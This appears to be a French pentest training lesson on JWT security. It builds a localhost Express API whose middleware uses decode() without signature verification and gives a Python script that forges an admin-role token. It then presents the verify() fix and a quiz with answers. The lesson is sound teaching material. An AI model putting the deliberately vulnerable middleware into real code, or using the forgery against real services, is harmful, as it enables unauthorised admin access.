# Web Pentest — Jour 12 : JWT et sécurité des API REST

[Ouvrir la version interactive](./jour-12-jwt-api.html)

**Parcours :** intermédiaire · Jour 12  
**Durée :** environ 120 minutes  
**Environnement :** Node.js, Express et `jsonwebtoken`, localhost uniquement

> **Laboratoire autorisé uniquement.** L'API écoute sur `127.0.0.1:3000`. Les comptes et données sont fictifs. Ne réutilisez pas les secrets du laboratoire.

## Objectifs

- Comprendre les trois parties d'un JWT.
- Distinguer le décodage de la vérification cryptographique.
- Identifier une validation incorrecte et son impact sur les rôles.
- Corriger et retester le middleware.

## JWT : encodage et signature

Un JWT signé a la forme `Header.Payload.Signature`. Le header et le payload sont encodés, pas chiffrés : ne placez pas de secrets dedans. `decode()` lit le contenu ; `verify()` vérifie la signature et les contraintes configurées. Un champ `role` visible ne constitue pas une preuve d'autorisation.

## Créer l'API vulnérable

```bash
mkdir -p ~/web-pentest/jour-12
cd ~/web-pentest/jour-12
npm init -y
npm install express jsonwebtoken
nano server.js
```

```javascript
const express = require("express");
const jwt = require("jsonwebtoken");

const app = express();
app.use(express.json({ limit: "4kb" }));
const secret = process.env.JWT_SECRET;
if (!secret) throw new Error("Définissez JWT_SECRET pour ce laboratoire");

const users = [
  { id: "user-001", username: "student", password: "student123", role: "user" },
  { id: "admin-001", username: "admin", password: "admin123", role: "admin" },
];

app.post("/login", (req, res) => {
  const { username, password } = req.body || {};
  const user = users.find(
    (item) => item.username === username && item.password === password
  );
  if (!user) return res.status(401).json({ error: "Identifiants incorrects" });
  const token = jwt.sign(
    { role: user.role },
    secret,
    {
      subject: user.id,
      expiresIn: "15m",
      algorithm: "HS256",
      issuer: "shopmaster.local",
      audience: "shopmaster-api",
    }
  );
  return res.json({ token });
});

function authenticate(req, res, next) {
  const [scheme, token] = (req.get("authorization") || "").split(" ");
  if (scheme !== "Bearer" || !token) {
    return res.status(401).json({ error: "Token manquant" });
  }
  const payload = jwt.decode(token);
  if (!payload || typeof payload !== "object" || !payload.sub) {
    return res.status(401).json({ error: "Token invalide" });
  }
  req.auth = payload;
  return next();
}

app.get("/api/me", authenticate, (req, res) => {
  res.json({ identity: req.auth.sub, role: req.auth.role });
});

app.get("/api/admin", authenticate, (req, res) => {
  if (req.auth.role !== "admin") {
    return res.status(403).json({ error: "Accès réservé" });
  }
  return res.json({ message: "Accès au panneau de démonstration" });
});

app.get("/health", (_req, res) => res.json({ status: "OK" }));
app.listen(3000, "127.0.0.1", () => {
  console.log("API locale sur http://127.0.0.1:3000");
});
```

Dans le premier terminal, créez un secret temporaire et lancez le service :

```bash
export JWT_SECRET="$(openssl rand -hex 32)"
node server.js
```

Les mots de passe en clair ne servent qu'à isoler le sujet. Une vraie application doit stocker des mots de passe hachés avec Argon2id ou bcrypt.

## Examiner puis tester

Connectez-vous avec le compte de démonstration et conservez le token dans votre terminal :

```bash
TOKEN=$(curl -sS -X POST http://127.0.0.1:3000/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"student","password":"student123"}' \
  | python3 -c 'import json,sys; print(json.load(sys.stdin)["token"])')
```

Le script suivant modifie le rôle dans une copie du token sans recalculer la signature. Utilisez-le uniquement pour l'API vulnérable sur localhost :

```bash
FORGED_TOKEN=$(python3 - "$TOKEN" <<'PY'
import base64
import json
import sys

header, encoded_payload, _signature = sys.argv[1].split(".")
encoded_payload += "=" * (-len(encoded_payload) % 4)
payload = json.loads(base64.urlsafe_b64decode(encoded_payload))
payload["role"] = "admin"
new_payload = base64.urlsafe_b64encode(
    json.dumps(payload, separators=(",", ":")).encode()
).rstrip(b"=").decode()
print(f"{header}.{new_payload}.invalid-signature")
PY
)

curl -i http://127.0.0.1:3000/api/admin \
  -H "Authorization: Bearer $FORGED_TOKEN"
```

Décodez localement le header et le payload (ne les transmettez pas à un service tiers). Utilisez Burp Repeater pour étudier `/api/me` et `/api/admin`. Dans le laboratoire, le middleware utilise `jwt.decode()` : un payload modifié peut être accepté sans signature valide. Ne testez jamais cette technique sur un service réel.

## Correction

Remplacez le décodage non vérifié par une vérification qui impose l'algorithme, l'émetteur et l'audience :

```javascript
try {
  const payload = jwt.verify(token, secret, {
    algorithms: ["HS256"],
    issuer: "shopmaster.local",
    audience: "shopmaster-api",
  });
  if (typeof payload.sub !== "string" ||
      !["user", "admin"].includes(payload.role)) {
    return res.status(401).json({ error: "Claims invalides" });
  }
  req.auth = payload;
} catch (error) {
  if (error instanceof jwt.JsonWebTokenError) {
    return res.status(401).json({ error: "Token invalide" });
  }
  return next(error);
}
```

Retestez : le token légitime d'un utilisateur doit accéder à `/api/me` et recevoir `403` sur `/api/admin`; un token modifié doit recevoir `401`. Un JWT valide identifie le sujet, mais chaque route doit toujours vérifier les permissions métier.

## Quiz

1. Combien de parties contient un JWT classique ?
   - a. Deux
   - b. Trois
   - c. Quatre
2. Quelle fonction de `jsonwebtoken` vérifie la signature ?
   - a. `decode`
   - b. `parse`
   - c. `verify`
3. Le payload d'un JWT signé est-il nécessairement chiffré ?
   - a. Oui
   - b. Non
4. Que signifie une réponse HTTP 403 ?
   - a. Accès refusé
   - b. Token absent
   - c. Connexion réussie
5. Pourquoi imposer une liste d'algorithmes ?
   - a. Pour réduire le payload
   - b. Pour limiter la validation aux algorithmes prévus
   - c. Pour cacher le token

### Réponses

1. **b** — header, payload et signature.
2. **c** — `verify()` vérifie cryptographiquement le token.
3. **b** — l'encodage Base64URL n'est pas un chiffrement.
4. **a** — l'identité peut être connue, mais l'accès refusé.
5. **b** — la politique cryptographique doit être explicite.

## Bilan

- [ ] J'ai lancé l'API locale avec un secret aléatoire.
- [ ] J'ai distingué les claims visibles de la signature.
- [ ] J'ai comparé `decode()` et `verify()`.
- [ ] J'ai rejeté le token modifié après correction.

Arrêtez le serveur avec `Ctrl+C`.

**Prochaine séance :** [BOLA/IDOR dans une API REST](./jour-13-bola-api.md).
